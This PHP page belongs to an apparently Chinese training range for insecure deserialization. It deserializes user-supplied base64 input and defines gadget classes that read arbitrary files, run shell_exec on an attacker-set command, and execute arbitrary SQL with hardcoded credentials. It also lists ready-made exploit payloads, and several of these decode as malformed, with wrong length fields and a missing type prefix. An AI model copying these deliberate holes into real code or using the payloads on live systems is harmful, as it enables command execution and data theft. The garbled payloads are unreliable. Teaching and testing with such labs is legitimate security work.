<?php
session_start();
require_once '../config.php';

// 反序列化漏洞模块
$msg = '';

// ====== 漏洞类1：有利用链的类 ======
class UserProfile {
    public $username;
    public $avatar;
    public $role;

    // __destruct 会在对象销毁时调用
    // 攻击者可以控制 $avatar 指向恶意文件
    public function __destruct() {
        if ($this->avatar && file_exists($this->avatar)) {
            // 模拟"加载头像" — 实际上只是读取文件
            // 如果控制为 /etc/passwd 或其他敏感文件...
            $content = file_get_contents($this->avatar);
            echo "<!-- Avatar Content: " . substr($content, 0, 100) . " -->";
        }
    }
}

// ====== 漏洞类2：RCE链 ======
class CacheManager {
    public $host = 'localhost';
    public $port = 80;
    public $command;

    public function __wakeup() {
        // ⚠️ 漏洞：__wakeup 中执行系统命令
        if ($this->command) {
            $output = shell_exec($this->command . " 2>&1");
            echo "<!-- CMD OUTPUT: " . $output . " -->";
        }
    }
}

// ====== 漏洞类3：SQL链 ======
class DataFetcher {
    public $query;
    public $conn;

    public function __toString() {
        // 在对象被当作字符串时执行SQL查询
        $conn = new mysqli('localhost', 'range_user', 'range_pass', 'range_db');
        $result = $conn->query($this->query);
        $data = '';
        if ($result) {
            while ($row = $result->fetch_assoc()) {
                $data .= implode('|', $row) . "\n";
            }
        }
        return $data;
    }
}

// 处理序列化数据
if (isset($_GET['data'])) {
    $data = $_GET['data'];
    // ⚠️ 漏洞：直接反序列化用户输入
    $obj = unserialize(base64_decode($data));
    $msg = "✅ 数据已反序列化";
    if (is_object($obj)) {
        $msg .= " | 对象类型: " . get_class($obj);
    }
}

// 生成测试 payload
function generatePayload($class, $props) {
    $obj = new $class();
    foreach ($props as $k => $v) {
        $obj->$k = $v;
    }
    return base64_encode(serialize($obj));
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🧩 PHP反序列化 - 靶场</title>
<link rel="stylesheet" href="../assets/style.css">
</head>
<body>
<div class="container">
    <h1>🧩 PHP反序列化</h1>
    <div class="vuln-card">
        <h2>📖 漏洞说明</h2>
        <p>代码使用 <code>unserialize(base64_decode(\$_GET['data']))</code> 直接反序列化用户输入。</p>
        <p>可通过魔术方法（__destruct, __wakeup, __toString 等）触发漏洞利用链。</p>
    </div>

    <div class="section">
        <h2>🎯 反序列化测试</h2>
        <form method="GET" style="margin:15px 0;">
            <input type="text" name="data" placeholder="Base64编码的序列化数据" style="padding:8px;width:450px;font-family:monospace;">
            <button type="submit">反序列化</button>
        </form>
        <?php if ($msg): ?><div style="color:#00ff88;background:#0a0e17;padding:8px;border-radius:6px;"><?= $msg ?></div><?php endif; ?>

        <div class="exploit-box">
            <h3>💥 EXP：构造Payload</h3>
            <pre># 1. 文件读取（利用 UserProfile.__destruct）：
TzoxMToiVXNlclByb2ZpbGUiOjM6e3M6ODoidXNlcm5hbWUiO3M6NDoidXNlciI7czo2OiJhdmF0YXIiO3M6MTY6Ii92YXIvd3d3L2h0bWwvY29uZmlnLnBocCI7czo0OiJyb2xlIjtzOjQ6InVzZXIiO30=

# 2. RCE（利用 CacheManager.__wakeup）：
需构造：
OjEzOiJDYWNoZU1hbmFnZXIiOjM6e3M6NDoiaG9zdCI7czo5OiJsb2NhbGhvc3QiO3M6NDoicG9ydCI7aTo4MDtzOjc6ImNvbW1hbmQiO3M6NjoiaWQiO30=

# 3. SQL注入（利用 DataFetcher.__toString）：
需构造 toString 触发场景</pre>
        </div>
    </div>

    <p><a href="../">← 返回首页</a></p>
</div>
</body>
</html>
